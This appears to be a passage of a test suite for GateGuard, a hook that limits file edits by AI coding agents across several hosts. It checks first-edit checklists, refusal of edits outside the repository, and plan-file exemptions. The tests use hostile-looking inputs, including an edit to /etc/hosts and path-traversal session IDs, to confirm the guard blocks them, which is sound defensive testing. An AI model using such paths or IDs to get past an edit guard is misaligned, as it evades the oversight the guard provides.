  await inEditTierRepo(async () => {
    const repo = process.cwd();
    process.chdir(path.join(repo, "docs"));
    for (const host of HOSTS) {
      for (const rel of ["docs/decisions.jsonl", ".claude/hooks/bkit-guardrails.cjs"]) {
        const outcomes = await editCalls(host, path.join(repo, rel), 2);
        expect(
          outcomes.map((o) => o.blocked),
          `${host}: ${rel}`,
        ).toEqual([true, true]);
        expect(outcomes[1].advisory, `${host}: ${rel}`).not.toContain("First edit to");
      }
    }
  });
});

it("shell advice › a shell edit from a subfolder acknowledges the file the edit tools name", async () => {
  const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
  const repo = fs.realpathSync(fs.mkdtempSync(path.join(GENERATED, "sub-repo-")));
  const env = { ...process.env };
  for (const key of ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"]) delete env[key];
  const init = spawnSync("git", ["init", "-q"], { cwd: repo, env, encoding: "utf-8" });
  expect(init.status, init.stderr).toBe(0);
  const sub = path.join(repo, "src");
  fs.mkdirSync(sub);
  fs.writeFileSync(path.join(sub, "notes.md"), "a\n");
  const file = path.join(sub, "notes.md");
  const before = process.cwd();
  process.chdir(sub);
  try {
    for (const host of SHELL_HOSTS) {
      const fresh = await run(host, { file, session: newSession(), env: { TMPDIR: tmp } });
      expect(fresh.advisory, `${host}: edit tool alone`).toContain("First edit to `notes.md`");
      const session = newSession();
      const shell = runShellHost(host, "sed -i s/a/b/ notes.md", session, sub, { TMPDIR: tmp });
      expect(shell.text, host).toContain("First edit to `notes.md`");
      // the shell call acknowledged `src/notes.md`, so the edit tool on that file is silent
      const edit = await run(host, { file, session, env: { TMPDIR: tmp } });
      expect(edit.advisory, `${host}: edit tool after the shell edit`).not.toContain(
        "First edit to",
      );
    }
  } finally {
    process.chdir(before);
  }
});

it("scratch › a shell write to tmp/ in a git repository prints no advisory and no checklist on the four shell hosts", () => {
  const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
  const repo = fs.realpathSync(fs.mkdtempSync(path.join(GENERATED, "scratch-repo-")));
  const env = { ...process.env };
  for (const key of ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"]) delete env[key];
  const init = spawnSync("git", ["init", "-q"], { cwd: repo, env, encoding: "utf-8" });
  expect(init.status, init.stderr).toBe(0);
  fs.mkdirSync(path.join(repo, "tmp"));
  fs.mkdirSync(path.join(repo, "src"));
  fs.writeFileSync(path.join(repo, "tmp", "notes.md"), "a\n");
  fs.writeFileSync(path.join(repo, "src", "notes.md"), "a\n");
  for (const host of SHELL_HOSTS) {
    const scratch = runShellHost(host, "echo x > tmp/notes.md", newSession(), repo, {
      TMPDIR: tmp,
    });
    expect(scratch.text, `${host}: tmp/ write`).not.toContain("edits files through the shell");
    expect(scratch.text, `${host}: tmp/ write`).not.toContain("First edit to");
    // the same command on a repo file still gets the advisory
    const tracked = runShellHost(host, "echo x > src/notes.md", newSession(), repo, {
      TMPDIR: tmp,
    });
    expect(tracked.text, `${host}: src/ write`).toContain("edits files through the shell");
  }
});

it("shell advice › every gateguard bundle holds what shellTargetBlocks calls", () => {
  const tmp = fs.mkdtempSync(path.join(GENERATED, "tmp-"));
  const dir = fs.mkdtempSync(path.join(GENERATED, "bundle-"));
  const saved = process.env.TMPDIR;
  process.env.TMPDIR = tmp;
  try {
    for (const template of [
      ".bkit/core/.claude/hooks/bkit-gateguard.cjs",
      ".bkit/core/.cursor/hooks/bkit-gateguard.cjs",
      ".bkit/core/.codex/hooks/bkit-gateguard.cjs",
      ".bkit/core/.agents/plugins/bkit/hooks/bkit-gateguard.cjs",
      ".bkit/core/.opencode/plugin/bkit-gateguard.js",
    ]) {
      const parts = [...fs.readFileSync(template, "utf-8").matchAll(/BKIT_PART ([a-z-]+\.js)/g)];
      const source = parts
        .map((m) => fs.readFileSync(path.join(".bkit/core/hooks", m[1]), "utf-8"))
        .join("\n");
      const script = `(function () {\nconst fs = require("node:fs");\nconst os = require("node:os");\nconst path = require("node:path");\nconst crypto = require("node:crypto");\n${source}\nreturn { shellTargetBlocks };\n})()`;
      const context = vm.createContext({
        require: createRequire(import.meta.url),
        process,
        Buffer,
      });
      const { shellTargetBlocks } = vm.runInContext(script, context);
      const blocks = shellTargetBlocks(["notes.md"], dir, newSession(), undefined);
      expect(blocks.length, template).toBe(1);
    }
  } finally {
    process.env.TMPDIR = saved;
  }
});

it("each host exempts only its own plan file", async () => {
  // Claude plan mode writes under `~/.claude/plans/`. No other host, and no other outside-repo
  // path on Claude, is exempt: those are still refused once.
  await inEditTierRepo(async () => {
    const claudePlan = path.join(os.homedir(), ".claude", "plans", "bkit-parity-plan.md");
    const notPlan = path.join(os.homedir(), ".claude", "plans-other", "bkit-parity-plan.md");

    const own = await editCalls("claude", claudePlan, 2);
    expect(own[0].blocked, "claude plan file").toBe(false);
    expect(own[0].advisory, "claude plan file").not.toContain("lies outside the repository");

    for (const host of HOSTS) {
      const other = await editCalls(host, notPlan, 1);
      expect(other[0].blocked, `${host}: another outside-repo path`).toBe(true);
      expect(other[0].advisory, `${host}: another outside-repo path`).toContain(
        "lies outside the repository",
      );
    }
    for (const host of HOSTS.filter((h) => h !== "claude")) {
      const foreign = await editCalls(host, claudePlan, 1);
      expect(foreign[0].blocked, `${host}: Claude's plan path`).toBe(true);
      expect(foreign[0].advisory, `${host}: Claude's plan path`).toContain(
        "lies outside the repository",
      );
    }
  });
});

it("Antigravity's swarm plan.json write is not held", async () => {
  // The `/swarm` coordinator (App 2.41.3) writes
  // `<app data dir>/brain/<conversation-id>/.system_generated/swarm/plan.json`, where the app data
  // dir is `ANTIGRAVITY_APP_DATA_DIR`. Only that file is exempt; the rest of the app data dir
  // and every other host stay refused once.
  await inEditTierRepo(async () => {
    const appData = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "gg-parity-appdata-")));
    const env = { ANTIGRAVITY_APP_DATA_DIR: appData };
    const session = newSession();
    const swarm = path.join(appData, "brain", session, ".system_generated", "swarm");
    fs.mkdirSync(swarm, { recursive: true });
    const plan = path.join(swarm, "plan.json");
    fs.writeFileSync(plan, "{}\n");
    const own = await run("antigravity", { file: plan, session, env });
    expect(own.advisory, "antigravity swarm plan.json").not.toContain(
      "lies outside the repository",
    );

    // Another file under the same folder, and one under brain/ elsewhere, is still held.
    const sibling = path.join(swarm, "notes.json");
    const elsewhere = path.join(appData, "brain", session, "other.json");
    for (const file of [sibling, elsewhere]) {
      fs.writeFileSync(file, "{}\n");
      const held = await run("antigravity", { file, session, env });
      expect(held.blocked, file).toBe(true);
      expect(held.advisory, file).toContain("lies outside the repository");
    }

    // No other host exempts it.
    for (const host of HOSTS.filter((h) => h !== "antigravity")) {
      const foreign = await run(host, { file: plan, session: newSession(), env });
      expect(foreign.blocked, `${host}: Antigravity's plan path`).toBe(true);
      expect(foreign.advisory, `${host}: Antigravity's plan path`).toContain(
        "lies outside the repository",
      );
    }
  });
});

it("Antigravity swarm plan.json outside os.tmpdir is allowed with no checklist hold", async () => {
  const scratchRoot = path.resolve("tmp");
  fs.mkdirSync(scratchRoot, { recursive: true });
  const appData = fs.realpathSync(fs.mkdtempSync(path.join(scratchRoot, "gg-parity-appdata-")));
  try {
    await inEditTierRepo(async () => {
      const env = { ANTIGRAVITY_APP_DATA_DIR: appData };
      const session = newSession();
      const swarm = path.join(appData, "brain", session, ".system_generated", "swarm");
      fs.mkdirSync(swarm, { recursive: true });
      const plan = path.join(swarm, "plan.json");
      fs.writeFileSync(plan, "{}\n");
      const own = await run("antigravity", { file: plan, session, env });
      expect(own.blocked).toBe(false);
      expect(own.advisory).toBe("");
    });
  } finally {
    fs.rmSync(appData, { recursive: true, force: true });
  }
});

it("Antigravity swarm plan.json is exempt when brain is a symlink", async () => {
  const scratchRoot = path.resolve("tmp");
  fs.mkdirSync(scratchRoot, { recursive: true });
  const appData = fs.realpathSync(fs.mkdtempSync(path.join(scratchRoot, "gg-parity-appdata-")));
  const realBrain = fs.realpathSync(fs.mkdtempSync(path.join(scratchRoot, "gg-parity-brain-")));
  try {
    fs.symlinkSync(realBrain, path.join(appData, "brain"));
    const session = newSession();
    const swarm = path.join(realBrain, session, ".system_generated", "swarm");
    fs.mkdirSync(swarm, { recursive: true });
    fs.writeFileSync(path.join(swarm, "plan.json"), "{}\n");
    const planViaSymlink = path.join(
      appData,
      "brain",
      session,
      ".system_generated",
      "swarm",
      "plan.json",
    );
    await inEditTierRepo(async () => {
      const env = { ANTIGRAVITY_APP_DATA_DIR: appData };
      const own = await run("antigravity", { file: planViaSymlink, session, env });
      expect(own.advisory).not.toContain("lies outside the repository");
      expect(own.blocked).toBe(false);
      expect(own.advisory).toBe("");
    });
  } finally {
    fs.rmSync(appData, { recursive: true, force: true });
    fs.rmSync(realBrain, { recursive: true, force: true });
  }
});

it("Antigravity holds another conversation's swarm plan.json and Windows cross-drive plan.json paths", async () => {
  const scratchRoot = path.resolve("tmp");
  const engineSource = fs.readFileSync(
    path.resolve(".bkit/core/hooks/gateguard-engine.js"),
    "utf-8",
  );
  fs.mkdirSync(scratchRoot, { recursive: true });
  const appData = fs.realpathSync(fs.mkdtempSync(path.join(scratchRoot, "gg-parity-appdata-")));
  try {
    const callerSession = newSession();
    const otherSession = newSession();
    const ownSwarm = path.join(appData, "brain", callerSession, ".system_generated", "swarm");
    const otherSwarm = path.join(appData, "brain", otherSession, ".system_generated", "swarm");
    fs.mkdirSync(ownSwarm, { recursive: true });
    fs.mkdirSync(otherSwarm, { recursive: true });
    const ownPlan = path.join(ownSwarm, "plan.json");
    const otherPlan = path.join(otherSwarm, "plan.json");
    fs.writeFileSync(ownPlan, "{}\n");
    fs.writeFileSync(otherPlan, "{}\n");

    await inEditTierRepo(async () => {
      const env = { ANTIGRAVITY_APP_DATA_DIR: appData };
      const other = await run("antigravity", { file: otherPlan, session: callerSession, env });
      expect(other.blocked, "other conversation's plan.json").toBe(true);
      expect(other.advisory, "other conversation's plan.json").toContain(
        "lies outside the repository",
      );

      const own = await run("antigravity", { file: ownPlan, session: callerSession, env });
      expect(own.blocked, "own conversation's plan.json").toBe(false);
      expect(own.advisory, "own conversation's plan.json").toBe("");
    });
  } finally {
    fs.rmSync(appData, { recursive: true, force: true });
  }

  const winAppData = "C:\\Users\\alice\\.gemini\\antigravity";
  const context = vm.createContext({
    fs: { ...fs, realpathSync: (p: string) => p },
    os,
    path: path.win32,
    process: { ...process, env: { ...process.env, ANTIGRAVITY_APP_DATA_DIR: winAppData } },
    Buffer,
  });
  const { isAntigravityPlanFile } = vm.runInContext(
    `(function () {\n${engineSource}\nreturn { isAntigravityPlanFile };\n})()`,
    context,
  ) as { isAntigravityPlanFile: (abs: string, sessionId?: string) => boolean };

  expect(
    isAntigravityPlanFile("D:\\.system_generated\\swarm\\plan.json", "conv-1"),
    "cross-drive plan.json with ordinary session",
  ).toBe(false);
  expect(
    isAntigravityPlanFile("D:\\.system_generated\\swarm\\plan.json", "D:"),
    "cross-drive plan.json with drive-letter session",
  ).toBe(false);
  expect(
    isAntigravityPlanFile(
      `${winAppData}\\brain\\conv-1\\.system_generated\\swarm\\plan.json`,
      "conv-1",
    ),
    "own conversation Windows plan.json",
  ).toBe(true);
  expect(
    isAntigravityPlanFile(
      `${winAppData}\\brain\\conv-2\\.system_generated\\swarm\\plan.json`,
      "conv-1",
    ),
    "other conversation Windows plan.json",
  ).toBe(false);
  for (const bad of ["", ".", "..", "a/b", "a\\b", "C:"]) {
    expect(
      isAntigravityPlanFile(
        `${winAppData}\\brain\\${bad}\\.system_generated\\swarm\\plan.json`,
        bad,
      ),
      `invalid session id ${JSON.stringify(bad)}`,
    ).toBe(false);
  }
});

it("a Codex subagent gets its own first-edit checklist", async () => {
  // Codex reports the parent's session_id inside a subagent, plus its own `agent_id`
  // (openai/codex codex-rs/hooks/schema/generated/pre-tool-use.command.input.schema.json).
  await inEditTierRepo(async () => {
    const file = "src/subagent-checklist.ts";
    touchInRepo(file);
    const session = newSession();
    const spawnCodex = (agentId?: string) => {
      const res = spawnSync("node", [CODEX_HOOK], {
        input: JSON.stringify({
          tool_name: "apply_patch",
          tool_input: {
            command: `*** Begin Patch\n*** Update File: ${file}\n@@\n-before\n+after\n*** End Patch`,
          },
          session_id: session,
          agent_id: agentId,
          cwd: process.cwd(),
        }),
        encoding: "utf-8",
        env: { ...process.env, BKIT_GATEGUARD: undefined },
      });
      return res.stdout;
    };
    expect(spawnCodex(), "parent first edit").toContain("First edit to");
    expect(spawnCodex(), "parent second edit").not.toContain("First edit to");
    expect(spawnCodex("sub-1"), "subagent first edit").toContain("First edit to");
    expect(spawnCodex("sub-1"), "subagent second edit").not.toContain("First edit to");
  });
});

it("GateGuard keeps in-repo checklists and outside-repo holds when os.homedir throws", async () => {
  const engineSource = fs.readFileSync(
    path.resolve(".bkit/core/hooks/gateguard-engine.js"),
    "utf-8",
  );
  const throwingOs = {
    ...os,
    homedir: () => {
      throw new Error("ENOENT: no home directory");
    },
  };
  const context = vm.createContext({
    fs,
    os: throwingOs,
    path,
    process: {
      ...process,
      argv: ["node", "bkit-gateguard.cjs"],
      env: { ...process.env, BKIT_GATEGUARD: undefined, ANTIGRAVITY_APP_DATA_DIR: undefined },
    },
    Buffer,
  });
  const { prepareAdvice, editTier } = vm.runInContext(
    `(function () {\n${engineSource}\nreturn { prepareAdvice, editTier };\n})()`,
    context,
  ) as {
    prepareAdvice: (
      filePath: string,
      sessionId: string,
      isNewFile: boolean,
      cwd: string,
      host: string,
    ) => { context: string } | null;
    editTier: (
      filePath: string,
      cwd: string,
      host: string,
      sessionId: string,
    ) => { tier: string; rel: string } | null;
  };

  await inEditTierRepo(async () => {
    touchInRepo("tsconfig.json");
    touchInRepo("src/a.ts");

    const claudeAdvice = prepareAdvice(
      path.join(process.cwd(), "tsconfig.json"),
      newSession(),
      false,
      process.cwd(),
      "claude",
    );
    expect(claudeAdvice?.context).toContain("[bkit GateGuard]");
    expect(claudeAdvice?.context).toContain("quality-gate config");

    const antigravityAdvice = prepareAdvice(
      path.join(process.cwd(), "src/a.ts"),
      newSession(),
      false,
      process.cwd(),
      "antigravity",
    );
    expect(antigravityAdvice?.context).toContain("[bkit GateGuard]");
    expect(antigravityAdvice?.context).toContain("First edit to `a.ts`");

    const outsideClaude = editTier("/etc/hosts", process.cwd(), "claude", newSession());
    expect(outsideClaude).toMatchObject({ tier: "refuse-once" });

    const outsideAntigravity = editTier("/etc/hosts", process.cwd(), "antigravity", newSession());
    expect(outsideAntigravity).toMatchObject({ tier: "refuse-once" });
  });
});

it("Antigravity swarm plan.json is allowed when workspacePaths[0] has no git root", () => {
  const scratchRoot = path.resolve("tmp");
  fs.mkdirSync(scratchRoot, { recursive: true });
  const appData = fs.realpathSync(fs.mkdtempSync(path.join(scratchRoot, "gg-parity-nogit-app-")));
  const nonGitWorkspace = fs.realpathSync(fs.mkdtempSync(path.join(GENERATED, "nogit-ws-")));
  try {
    const session = newSession();
    const swarm = path.join(appData, "brain", session, ".system_generated", "swarm");
    fs.mkdirSync(swarm, { recursive: true });
    const plan = path.join(swarm, "plan.json");
    fs.writeFileSync(plan, "{}\n");

    const res = spawnSync("node", [ANTIGRAVITY_HOOK], {
      input: JSON.stringify({
        conversationId: session,
        toolCall: {
          name: "write_to_file",
          args: { TargetFile: plan, toolAction: "Writing plan", toolSummary: "Write" },
        },
        workspacePaths: [nonGitWorkspace],
      }),
      encoding: "utf-8",
      env: { ...process.env, BKIT_GATEGUARD: undefined, ANTIGRAVITY_APP_DATA_DIR: appData },
    });
    expect(res.status).toBe(0);
    const out = JSON.parse(res.stdout.trim()) as { decision?: string; reason?: string };
    expect(out).toEqual({ decision: "allow" });
  } finally {
    fs.rmSync(appData, { recursive: true, force: true });
  }
});
